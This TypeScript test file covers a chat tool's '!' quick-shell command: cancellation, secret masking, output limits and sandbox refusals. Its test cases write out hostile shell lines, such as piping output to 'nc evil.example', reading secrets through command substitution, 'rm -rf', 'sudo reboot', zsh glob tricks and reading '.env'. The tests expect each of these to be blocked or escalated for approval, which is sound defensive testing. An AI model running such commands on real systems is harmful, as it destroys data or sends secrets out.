import { mkdtemp, rm, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import path from "node:path";
import {
  LocalSandbox,
  type ModelProvider,
  type SandboxCommandResult,
  type SandboxRunCommand,
  type ToolApprovalRequest,
  type ToolDefinition
} from "@omega/core";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { chatTools } from "./agent-runtime.js";
import { makeChatApproveTool, quickShellEscalation } from "./approval-gate.js";
import { handleQuickShell, needsKeyboard, shellCommandTypedInChatNotice } from "./input-workflow.js";
import { chatSandboxPolicy } from "./sandbox-policy.js";
import type { ChatConfirmRequest } from "./types.js";
import { sandboxPolicyRefusalReason } from "./approval-decline-copy.js";
import { asBuiltInCall } from "./built-in-request.test-helper.js";

function capture(): { readonly stdout: { write(value: string): boolean }; readonly text: () => string } {
  const buffer: string[] = [];
  return {
    stdout: {
      write(value: string): boolean {
        buffer.push(value);
        return true;
      }
    },
    text: () => buffer.join("")
  };
}

function quickShellHarness(globalJson = false, isTty?: boolean) {
  const out = capture();
  const runCalls: string[] = [];
  const sandbox = {
    async run(command: { readonly command: string; readonly args?: readonly string[] }) {
      runCalls.push([command.command, ...(command.args ?? [])].join(" "));
      return { stdout: "", stderr: "", exitCode: 0, timedOut: false };
    }
  } as unknown as LocalSandbox;
  return {
    out,
    runCalls,
    run: (command: string) => handleQuickShell({
      command,
      sandbox,
      io: { stdout: out.stdout },
      json: globalJson,
      ...(isTty !== undefined ? { isTty } : {}),
      escalation: () => undefined,
      confirm: async () => false
    })
  };
}

/**
 * T5 — the seam that makes "Esc cancels a running `!cmd`" possible at all.
 *
 * The TUI's Esc becomes an AbortSignal; the sandbox turns that signal into a SIGTERM (then SIGKILL)
 * of the spawned child's process GROUP. Between the two lives this function, which used to accept no
 * signal at all — so Esc had nothing to reach, and the command ran to completion while the HUD
 * claimed "working… Esc or Ctrl-C to interrupt". These pin the hand-off itself; the end-to-end kill
 * (a real process that must be dead after Esc) is proven in `tui/turn-cancel.test.ts`.
 */
beforeEach(() => vi.stubEnv("OMEGA_SHELL", "bash"));
afterEach(() => vi.unstubAllEnvs());

describe("quick shell cancellation (T5)", () => {
  function cancellableHarness() {
    const out = capture();
    const seen: (AbortSignal | undefined)[] = [];
    const sandbox = {
      async run(command: { readonly signal?: AbortSignal }) {
        seen.push(command.signal);
        return { stdout: "", stderr: "", exitCode: 0, timedOut: false };
      }
    } as unknown as LocalSandbox;
    return {
      seen,
      out,
      run: (command: string, signal?: AbortSignal) => handleQuickShell({
        command,
        sandbox,
        io: { stdout: out.stdout },
        json: false,
        escalation: () => undefined,
        confirm: async () => true,
        ...(signal !== undefined ? { signal } : {})
      })
    };
  }

  it("hands the caller's cancel signal to the sandbox — what turns Esc into a process kill", async () => {
    const h = cancellableHarness();
    const controller = new AbortController();

    await h.run("echo hi", controller.signal);

    expect(h.seen).toHaveLength(1);
    expect(h.seen[0], "no signal reached the sandbox: Esc would have nothing to cancel").toBe(controller.signal);
  });

  it.each([false, true])("says that a line was stopped when the sandbox has no end to tell (JSON %s)", async (json) => {
    const out = capture();
    const controller = new AbortController();
    const endings: string[] = [];
    const run = (refusal?: string) => handleQuickShell({
      command: "node server.mjs",
      sandbox: {
        async run(command: { readonly signal?: AbortSignal }) {
          controller.abort();
          if (refusal !== undefined) throw new Error(refusal);
          command.signal?.throwIfAborted();
        }
      } as unknown as LocalSandbox,
      io: { stdout: out.stdout },
      json,
      escalation: () => undefined,
      confirm: async () => true,
      signal: controller.signal,
      onNoResult: (how) => void endings.push(how)
    });

    await run();
    expect(out.text()).toContain(json ? '{"bash":"node server.mjs","cancelled":true}' : "$ node server.mjs\n  \u2502 \u21b3 stopped\n");
    expect(out.text()).not.toContain("aborted");
    expect(endings).toEqual([]); // it may have run: only a refusal says that it did not
    await run("Sandbox policy forbids this");
    expect(out.text()).toContain("Sandbox policy forbids this");
    expect(endings).toEqual(["refused"]);
  });

  it("says so too when the row of the command stopped it, by a signal that nobody handed in here", async () => {
    const out = capture();
    await handleQuickShell({
      command: "node server.mjs",
      sandbox: { run: async () => AbortSignal.abort().throwIfAborted() } as unknown as LocalSandbox,
      io: { stdout: out.stdout },
      json: false,
      escalation: () => undefined,
      confirm: async () => true
    });
    expect(out.text()).toContain("$ node server.mjs\n  \u2502 \u21b3 stopped\n");
    expect(out.text()).not.toContain("aborted");
  });

  it("passes no signal when the caller has no cancel surface (line mode is unchanged)", async () => {
    const h = cancellableHarness();

    await h.run("echo hi");

    expect(h.seen).toEqual([undefined]);
  });

  it("keeps the risk gate ahead of the signal — a declined command is never spawned", async () => {
    const out = capture();
    const seen: (AbortSignal | undefined)[] = [];
    const sandbox = {
      async run(command: { readonly signal?: AbortSignal }) {
        seen.push(command.signal);
        return { stdout: "", stderr: "", exitCode: 0, timedOut: false };
      }
    } as unknown as LocalSandbox;
    const controller = new AbortController();

    await handleQuickShell({
      command: "echo hi",
      sandbox,
      io: { stdout: out.stdout },
      json: false,
      escalation: () => "unknown_destructive_shape",
      confirm: async () => false,
      signal: controller.signal
    });

    expect(seen).toEqual([]);
    expect(out.text()).toContain("declined");
  });
});

describe("quick shell input workflow", () => {
  it("emits typed command errors for missing shell commands in inline JSON mode", async () => {
    const h = quickShellHarness();

    await h.run(" --json");

    expect(h.runCalls).toEqual([]);
    expect(JSON.parse(h.out.text().trim()) as unknown).toEqual({
      commandError: expect.objectContaining({
        protocol: "omega-chat-command-error/v0",
        input: "! --json",
        token: "!",
        reason: "missing-arguments",
        args: "--json",
        detail: "missing shell command",
        valid: ["! <command>", "! --json <command>"],
        examples: ["!git status --short", "! --json npm test"],
        next: {
          help: "!help",
          related: "/run --json"
        }
      })
    });
  });

  it("uses global JSON mode for missing shell commands", async () => {
    const h = quickShellHarness(true);

    await h.run("");

    expect(h.runCalls).toEqual([]);
    expect(JSON.parse(h.out.text().trim()) as unknown).toEqual({
      commandError: expect.objectContaining({
        protocol: "omega-chat-command-error/v0",
        input: "!",
        token: "!",
        reason: "missing-arguments",
        detail: "missing shell command"
      })
    });
  });

  it("keeps human quick-shell help as the no-command affordance", async () => {
    const h = quickShellHarness();

    await h.run("");
    await h.run("help");

    expect(h.runCalls).toEqual([]);
    expect(h.out.text()).toMatch(/runs a shell command line/i);
    expect(h.out.text()).not.toContain("omega-chat-command-error/v0");
  });

  describe("in JSON mode, what the receipt leaves out", () => {
    const KEY = "sk-" + "proj-" + "Zk4".repeat(12);
    async function run(command: string, result: { readonly stdout?: string; readonly stderr?: string; readonly exitCode?: number }, personTyped = false) {
      const out = capture();
      const err = capture();
      await handleQuickShell({
        command,
        sandbox: { async run() { return { stdout: "", stderr: "", exitCode: 0, timedOut: false, ...result }; } } as unknown as LocalSandbox,
        io: { stdout: out.stdout, stderr: err.stdout, ...(personTyped ? { personTyped } : {}) },
        json: true,
        escalation: () => undefined,
        confirm: async () => true
      });
      return { out: out.text(), err: err.text() };
    }

    it("goes to stderr, and stdout stays the one record a script reads", async () => {
      const { out, err } = await run("npm test", { stdout: "2 tests\n", stderr: "a.test.js failed\n", exitCode: 1 });
      expect(out).toBe('{"bash":"npm test","exitCode":1,"timedOut":false}\n');
      expect(err).toBe("  ! $ npm test\n  \u2502 2 tests\n  \u2502 a.test.js failed\n");
      expect(await run("true", {})).toEqual({ out: '{"bash":"true","exitCode":0,"timedOut":false}\n', err: "" });
    });

    it("is masked, and only the end of a long output is shown", async () => {
      const { err } = await run("npm test", { stdout: `${"x".repeat(9_000)}\nkey ${KEY}\nthe reason` });
      expect(err).toMatch(/\(the last 4000 of \d+ characters\)/u);
      expect(err).toContain("the reason");
      expect(err).not.toContain(KEY);
      expect(err.length).toBeLessThan(4_200);
    });

    it("holds the help text, which was not shown at all", async () => {
      const { out, err } = await run("help", {});
      expect(out).toBe("");
      expect(err).toMatch(/runs a shell command line/i);
    });

    it("is part of the command's output in the full-screen chat, where stderr is the screen", async () => {
      const { out, err } = await run("ls", { stdout: "a.ts\n" }, true);
      expect(err).toBe("");
      expect(out).toBe('  ! $ ls\n  \u2502 a.ts\n{"bash":"ls","exitCode":0,"timedOut":false}\n');
    });
  });

  it("shows and clears a running indicator for TTY human quick shell commands", async () => {
    const h = quickShellHarness(false, true);

    await h.run("echo hi");

    const text = h.out.text();
    expect(h.runCalls).toEqual(["echo hi"]);
    expect(text).toContain("\r  ⠋ running echo hi 0s | sandboxed\u001b[K");
    expect(text).toContain("\r  \u001b[K");
    expect(text).toContain("\n  ┌─ ! $ echo hi\n");
  });

  it("suppresses the running indicator for JSON and non-TTY quick shell commands", async () => {
    const json = quickShellHarness(true, true);
    const nonTty = quickShellHarness(false, false);

    await json.run("echo hi");
    await nonTty.run("echo hi");

    expect(JSON.parse(json.out.text().trim()) as unknown).toEqual({
      bash: "echo hi",
      exitCode: 0,
      timedOut: false
    });
    expect(json.out.text()).not.toContain("running echo hi");
    expect(json.out.text()).not.toContain("\u001b[K");
    expect(nonTty.out.text()).toContain("\n  ┌─ ! $ echo hi\n");
    expect(nonTty.out.text()).not.toContain("running echo hi");
    expect(nonTty.out.text()).not.toContain("\u001b[K");
  });
});

/**
 * F32 — a `!` line is a SHELL command line. `! ls && git status` used to run `ls` with `&&`, `git`
 * and `status` as file names: the quick shell split on whitespace and spawned the first word. It now
 * plans the line with `terminal_exec`'s own planner and spawns what `terminal_exec` would spawn, and
 * a line bash evaluates is graded by the terminal gate's own safety net. Real execution (pipes, `||`,
 * `$HOME`, Esc on a pipeline) is proven end to end in `tui/quick-shell-lines.test.ts`.
 */
describe.skipIf(process.platform === "win32")("F32 — quick shell runs the whole line like terminal_exec", () => {
  function spawnHarness(confirmAnswer = false) {
    const out = capture();
    const spawned: Array<readonly string[]> = [];
    const prompts: ChatConfirmRequest[] = [];
    const sandbox = {
      async run(command: { readonly command: string; readonly args?: readonly string[] }) {
        spawned.push([command.command, ...(command.args ?? [])]);
        return { stdout: "", stderr: "", exitCode: 0, timedOut: false };
      }
    } as unknown as LocalSandbox;
    return {
      out,
      spawned,
      prompts,
      run: (command: string) => handleQuickShell({
        command,
        sandbox,
        io: { stdout: out.stdout },
        json: false,
        escalation: quickShellEscalation,
        confirm: async (request) => { prompts.push(request); return confirmAnswer; }
      })
    };
  }

  it("spawns a line with shell syntax exactly as terminal_exec does: `bash -lc <line>`", async () => {
    const lines = ["ls && git status", "echo a | tr a b", "false || echo ok", "echo $HOME", "ls *.ts", "cd src; ls"];
    for (const line of lines) {
      const h = spawnHarness();
      await h.run(line);
      const viaTerminal = recordingSandbox();
      await chatTerminalExec().execute({ command: line }, { sandbox: viaTerminal } as never);
      expect(h.spawned, line).toEqual([["bash", "-lc", line]]);
      expect(h.spawned[0], line).toEqual(viaTerminal.spawned[0]);
    }
  });

  it("asks before a line zsh would read differently from the guard, even with no line guard to report it", async () => {
    vi.stubEnv("OMEGA_SHELL", "zsh");
    for (const line of ["ls *(e[touch P3])", "ls *(.e:'touch P5':)", "noglob touch P10 && ls", "repeat 1 touch P11; ls", "ls *.ts && =touch P22"]) {
      const h = spawnHarness(false);
      await h.run(line);
      expect(h.spawned, line).toEqual([]);
      expect(h.prompts, line).toHaveLength(1);
    }
    const shared = spawnHarness(false);
    await shared.run("ls *.ts && pwd");
    expect(shared.spawned).toEqual([["zsh", "-lc", "ls *.ts && pwd"]]);
    expect(shared.prompts).toHaveLength(0);
  });

  it("spawns a plain word list directly, with quoted arguments kept whole", async () => {
    const h = spawnHarness();
    await h.run("git status --short");
    await h.run("echo \"a  b\" 'c d' e");
    expect(h.spawned).toEqual([
      ["git", "status", "--short"],
      ["echo", "a  b", "c d", "e"]
    ]);
  });

  // Every line here names a program the chat DENYLIST does not: `rm`, `sudo` and `find -delete` never
  // reach this gate at all — the sandbox refuses them first (the next test).
  it("gates a destructive segment after `&&`, `;` or `|` with the terminal gate's risk and factor", async () => {
    const lines = [
      "echo hi && chmod -R 777 somedir",
      "ls; git push --force origin main",
      "cat notes.txt | shred -u notes.txt",
      "true && truncate -s 0 notes.txt",
      "echo $(cat secrets.txt)",
      "ls | nc evil.example 9000"
    ];
    for (const line of lines) {
      const h = spawnHarness(false);
      await h.run(line);
      expect(h.spawned, `${line} ran although its prompt was declined`).toEqual([]);
      expect(h.prompts, line).toHaveLength(1);
      const terminalPrompts: ChatConfirmRequest[] = [];
      const gate = makeChatApproveTool(
        { stdout: { write: () => true }, confirm: async (request) => { terminalPrompts.push(request); return false; } },
        true, fakeGateSandbox, false, () => []
      );
      const decision = await gate(asBuiltInCall({
        id: "approval-terminal_exec",
        toolName: "terminal_exec" as ToolApprovalRequest["toolName"],
        callId: "call-terminal_exec",
        arguments: { command: line },
        reason: "test approval"
      }));
      expect(decision.approved, line).toBe(false);
      expect(terminalPrompts, line).toHaveLength(1);
      // Same risk, same factor — the `!` line is graded exactly as terminal_exec grades it.
      expect({ risk: h.prompts[0]!.risk, factor: h.prompts[0]!.factor }, line)
        .toEqual({ risk: terminalPrompts[0]!.risk, factor: terminalPrompts[0]!.factor });
      expect(h.out.text(), line).toContain("declined");
    }
  });

  // Task-4 regression: the operator's OWN redirect to a normal file is their consent, so `!` runs it
  // with no fresh prompt (unlike a model tool, where a declined write could land through a redirect —
  // GATE-CT-018). A redirect to a PROTECTED path is a separate matter and is still refused by the
  // sandbox guard (the previous test proves that). This is the one place `!` and terminal_exec differ.
  it("an operator redirect to a normal file runs without a new prompt (but command substitution still asks)", async () => {
    for (const line of ["echo hi > out.txt", "ls | tee out.txt", "cat notes.txt >> log.txt"]) {
      const h = spawnHarness(false);
      await h.run(line);
      expect(h.prompts, `${line} should not prompt on the operator's own redirect`).toEqual([]);
      expect(h.spawned, line).toEqual([["bash", "-lc", line]]);
    }
    // A command-substitution payload is still escalated on `!` — the redirect split is narrow.
    const sub = spawnHarness(false);
    await sub.run("echo $(cat secrets.txt) > out.txt");
    expect(sub.prompts).toHaveLength(1);
    expect(sub.prompts[0]!.factor).toBe("command_substitution_shape");
    expect(sub.spawned).toEqual([]);
  });

  it("with the real chat sandbox, a denied program or protected path anywhere in the line is refused before any prompt — on `!` and on terminal_exec alike", async () => {
    const dir = await mkdtemp(path.join(tmpdir(), "omega-f32-refuse-"));
    try {
      await writeFile(path.join(dir, ".env"), "SECRET\n", "utf8");
      const spawned: Array<readonly string[]> = [];
      class RecordingChatSandbox extends LocalSandbox {
        override async run(command: SandboxRunCommand): Promise<SandboxCommandResult> {
          spawned.push([command.command, ...(command.args ?? [])]);
          return { stdout: "", stderr: "", exitCode: 0, timedOut: false };
        }
      }
      const sandbox = new RecordingChatSandbox(chatSandboxPolicy(dir, { confineShell: "off" }));
      const cases: ReadonlyArray<readonly [string, string]> = [
        ["echo hi && rm -rf somedir", "Sandbox command is denied by policy: rm"],
        ["ls; sudo reboot", "Sandbox command is denied by policy: sudo"],
        ["true && find . -name '*.tmp' -delete", "Sandbox command is denied by policy: rm (find -delete)"],
        ["echo notes.txt | xargs rm", "Sandbox command is denied by policy: rm"],
        ["cat .en?", "Sandbox anti-leak policy forbids command referencing protected path: .env"]
      ];
      for (const [line, refusal] of cases) {
        const out = capture();
        const prompts: ChatConfirmRequest[] = [];
        await handleQuickShell({
          command: line,
          sandbox,
          io: { stdout: out.stdout },
          json: false,
          escalation: quickShellEscalation,
          confirm: async (request) => { prompts.push(request); return true; }
        });
        expect(out.text(), line).toContain(`⚠ ${refusal}`);
        expect(prompts, line).toEqual([]);
        const terminalPrompts: ChatConfirmRequest[] = [];
        const gate = makeChatApproveTool(
          { stdout: { write: () => true }, confirm: async (request) => { terminalPrompts.push(request); return true; } },
          true, sandbox, false, () => []
        );
        const decision = await gate(asBuiltInCall({
          id: "approval-terminal_exec",
          toolName: "terminal_exec" as ToolApprovalRequest["toolName"],
          callId: "call-terminal_exec",
          arguments: { command: line },
          reason: "test approval"
        }));
        // The sandbox's refusal, said as a POLICY refusal before any prompt (never "the operator declined").
        expect(decision, line).toMatchObject({ approved: false, reason: sandboxPolicyRefusalReason(refusal) });
        expect(terminalPrompts, line).toEqual([]);
      }
      expect(spawned).toEqual([]);

      // `--json` reports the same refusal as a blocked record.
      const json = capture();
      await handleQuickShell({ command: "--json rm x", sandbox, io: { stdout: json.stdout }, json: false, escalation: quickShellEscalation, confirm: async () => true });
      expect(JSON.parse(json.text())).toEqual({ bash: "rm x", blocked: "Sandbox command is denied by policy: rm" });
    } finally {
      await rm(dir, { recursive: true, force: true });
    }
  });

  it("keeps the operator's low and moderate lines prompt-free", async () => {
    for (const line of ["ls && git status", "npm test 2>&1 | tail -20", "curl -s https://example.com | head -5"]) {
      const h = spawnHarness(false);
      await h.run(line);
      expect(h.prompts, line).toEqual([]);
      expect(h.spawned, line).toEqual([["bash", "-lc", line]]);
    }
  });
});

function recordingSandbox(): { readonly spawned: Array<readonly string[]>; run(command: SandboxRunCommand): Promise<SandboxCommandResult> } {
  const spawned: Array<readonly string[]> = [];
  return {
    spawned,
    async run(command: SandboxRunCommand): Promise<SandboxCommandResult> {
      spawned.push([command.command, ...(command.args ?? [])]);
      return { exitCode: 0, stdout: "", stderr: "", timedOut: false };
    }
  };
}

const fakeGateSandbox = { readFile: async () => { throw new Error("unused"); } } as unknown as LocalSandbox;

function chatTerminalExec(): ToolDefinition {
  const provider: ModelProvider = { id: "fake-provider", supports: ["text"], generate: async () => ({ content: "" }) };
  return chatTools(provider).find((tool) => tool.name === "terminal_exec")!;
}

/**
 * A `!` command's output is shown in the transcript, so it is bounded: one `!yes | head -c 2000000` used to paint a
 * million rows and crash chat with a heap OOM. Progress frames (`\r`) show their final frame, not every frame glued.
 */
describe("quick shell output display", () => {
  async function runWithOutput(stdout: string, stderr = ""): Promise<string> {
    const out = capture();
    const sandbox = {
      async run() {
        return { stdout, stderr, exitCode: 0, timedOut: false };
      }
    } as unknown as LocalSandbox;
    await handleQuickShell({
      command: "cmd",
      sandbox,
      io: { stdout: out.stdout },
      json: false,
      escalation: () => undefined,
      confirm: async () => false
    });
    return out.text();
  }

  it("bounds a huge output to a short head and tail with a hidden-lines note", async () => {
    const text = await runWithOutput("y\n".repeat(1_000_000));
    expect(text.split("\n").length).toBeLessThan(400);
    expect(text.length).toBeLessThan(40_000);
    expect(text).toMatch(/lines hidden/u);
    expect(text).toContain("↳ exit 0");
  });

  it("bounds a huge output with distinct lines too", async () => {
    const lines = Array.from({ length: 50_000 }, (_, i) => `row-${i.toString(36)}-${"z".repeat(i % 17)}`);
    const text = await runWithOutput(`${lines.join("\n")}\n`);
    expect(text.split("\n").length).toBeLessThan(400);
    expect(text).toContain(lines[0]!);
    expect(text).toContain(lines[lines.length - 1]!);
  });

  it("bounds one very long line by characters", async () => {
    const text = await runWithOutput("x".repeat(2_000_000));
    expect(text.length).toBeLessThan(40_000);
  });

  it("shows the final carriage-return frame instead of every frame glued together", async () => {
    const text = await runWithOutput("a\rb\nprogress 10%\rprogress 20%\rprogress 30%\n");
    expect(text).toContain("│ b\n");
    expect(text).toContain("│ progress 30%\n");
    expect(text).not.toContain("progress 10%");
    expect(text).not.toContain("\r");
  });

  it("applies the same bounds to stderr", async () => {
    const text = await runWithOutput("", "e\n".repeat(200_000));
    expect(text.split("\n").length).toBeLessThan(400);
  });

  it("leaves a small output unchanged", async () => {
    const text = await runWithOutput("one\ntwo\n");
    expect(text).toContain("  │ one\n  │ two\n");
  });
});

describe("an Omega shell command typed into the chat", () => {
  it("names what to type in the chat instead, and never repeats what was typed", () => {
    expect(shellCommandTypedInChatNotice("omega mcp add files --env TOKEN=t npx -y @scope/files ")).toBe(
      "that is a command for your shell — here, type /mcp add …"
    );
    for (const shellOnly of ["omega mcp remove files", "omega mcp test files"]) {
      expect(shellCommandTypedInChatNotice(shellOnly)).toBe(
        "that is a command for your shell — leave the chat first, or run it in another terminal"
      );
    }
    expect(shellCommandTypedInChatNotice("omega mcp list")).toMatch(/type \/mcp list$/u);
    expect(shellCommandTypedInChatNotice("omega login openai")).toContain("type /login");
    expect(shellCommandTypedInChatNotice("omega setup")).toContain("type /login");
    expect(shellCommandTypedInChatNotice("omega chat --continue")).toContain("type /resume to open an earlier chat");
  });

  it("stays silent for questions, other commands and longer messages", () => {
    for (const text of ["omega login fails, why?", "omega mcp is slow today", "omega run it", "omega", "what does omega mcp add do", "omega setup\nthen what?"]) {
      expect(shellCommandTypedInChatNotice(text), text).toBeUndefined();
    }
  });
});

describe("how a `!` line that ran has ended", () => {
  const ends = async (result: object | Error, command = "echo hi", json = false) => {
    const said: string[] = [];
    await handleQuickShell({
      command,
      sandbox: {
        run: async () => {
          if (result instanceof Error) throw result;
          return { stdout: "", stderr: "", exitCode: 0, timedOut: false, ...result };
        }
      } as unknown as LocalSandbox,
      io: { stdout: capture().stdout },
      json,
      escalation: () => undefined,
      confirm: async () => true,
      onNoResult: (how) => said.push(`no result: ${how}`),
      onEnd: (how) => said.push(how)
    });
    return said;
  };

  it("is told only when it did not end well", async () => {
    expect(await ends({})).toEqual([]);
    expect(await ends({ exitCode: 7 })).toEqual(["exit 7"]);
    expect(await ends({ exitCode: 7 }, "echo hi", true)).toEqual(["exit 7"]);
    expect(await ends({ exitCode: 1, timedOut: true, signal: "SIGTERM" })).toEqual(["timed out"]);
    expect(await ends({ exitCode: 1, signal: "SIGKILL" })).toEqual(["killed by SIGKILL"]);
    expect(await ends({ exitCode: 1, cancelled: true })).toEqual(["stopped"]);
    expect(await ends(Object.assign(new Error("over"), { name: "AbortError" }))).toEqual(["stopped"]);
    expect(await ends({}, "help")).toEqual([]);
  });

  it("is not told of a line without an exit code: that has a word of its own", async () => {
    expect(await ends(new Error("connection lost"))).toEqual(["no result: command failed"]);
    expect(await ends(new Error("Sandbox command is denied by policy: rm"))).toEqual(["no result: refused"]);
  });
});

describe("a `!` line that needs the keyboard", () => {
  it.each([
    "vim a.txt", "/usr/bin/vim a.txt", "cd src && nano 'my file.txt'", "EDITOR=vim git commit", "env A=1 less a.txt", "git log | less", "top",
    "python3", "node", "bash", "psql -h localhost shop", "sqlite3 a.db", "ssh me@host", "ssh -p 22 -i key me@host", "ssh -t me@host top", "ssh-keygen -t ed25519",
    "git commit", "git commit --amend", "git -C sub commit -a", "git rebase -i HEAD~3", "git add -p", "npm init", "npm create vite@latest", "npx create-next-app",
    "gh auth login", "docker run --rm -it alpine sh", "kubectl exec -it pod -- sh", "read -p 'name? ' x; echo $x", "tmux", "tmux attach"
  ])("%s gets the terminal", (line) => {
    expect(needsKeyboard(line)).toBe(true);
  });

  it.each([
    // What these print belongs into the chat.
    "ls -la", "cat vim.txt", "echo 'a; vim b'", "echo vim", "grep -r less .", "ssh me@host ls -la", "ssh -p 22 me@host uptime", "top -b -n 1", "man --version", "vim --version",
    "python3 a.py", "python3 -c 'print(1)'", "cat a.sql | psql shop", "echo 1 | python3", "python3 < a.py", "node -e 1", "bash a.sh", "psql -c 'select 1' shop", "psql shop < dump.sql",
    "sqlite3 a.db 'select 1'", "less a.txt | head", "less a.txt > b.txt", "ssh-keygen -t ed25519 -N '' -f key", "ssh-add -l",
    "git commit -m 'read me'", "git commit -am done", "git commit --message=done", "git commit --amend --no-edit", "git rebase main", "git add .", "git log", "git show commit",
    "npm init -y", "npm install", "npm run login", "npx vitest", "docker run --rm alpine ls", "docker ps", "tmux ls", "tmux new -d -s a", "# vim", ""
  ])("%s runs as before", (line) => {
    expect(needsKeyboard(line)).toBe(false);
  });

  const typed = async (line: string, json = false) => {
    const runs: string[][] = [];
    const inspected: string[][] = [];
    const seen: string[] = [];
    const cards: ChatConfirmRequest[] = [];
    let isGiven = false;
    await handleQuickShell({
      command: line,
      sandbox: {
        inspectCommand: async ({ command, args }: SandboxRunCommand) => {
          inspected.push([command, ...(args ?? [])]);
          return { unresolved: [] };
        },
        run: async ({ command, args }: SandboxRunCommand) => {
          seen.push(isGiven ? "run in the terminal" : "run");
          runs.push([command, ...(args ?? [])]);
          return { stdout: "", stderr: "", exitCode: 0, timedOut: false };
        }
      } as unknown as LocalSandbox,
      io: { stdout: capture().stdout },
      json,
      escalation: () => (line.includes("secret") ? "asks" : undefined),
      confirm: async (request) => {
        cards.push(request);
        seen.push("asked");
        return false;
      },
      terminal: {
        device: () => "/dev/pts/7",
        give: async (run) => {
          isGiven = true;
          return run().finally(() => (isGiven = false));
        }
      }
    });
    return { runs, inspected, seen, cards };
  };

  it.skipIf(process.platform === "win32")("is looked at as it was typed and runs in the sandbox with the terminal in the place of the pipes", async () => {
    const { runs, inspected, seen } = await typed("vim a.txt");
    expect(inspected).toEqual([["vim", "a.txt"]]);
    expect(runs).toEqual([[expect.any(String), "-lc", "{ vim a.txt\n} </dev/pts/7 >/dev/pts/7 2>&1"]]);
    expect(seen).toEqual(["run in the terminal"]);
    expect((await typed("ls -la")).runs).toEqual([["ls", "-la"]]);
    expect((await typed("vim a.txt", true)).runs).toEqual([["vim", "a.txt"]]);
  });

  it("is asked about before the terminal is given away, with the words that were typed", async () => {
    const { runs, seen, cards } = await typed("vim secret.txt");
    expect(seen).toEqual(["asked"]);
    expect(runs).toEqual([]);
    expect(cards[0]!.command).toBe("vim secret.txt");
    expect(JSON.stringify(cards)).not.toContain("/dev/pts");
  });
});
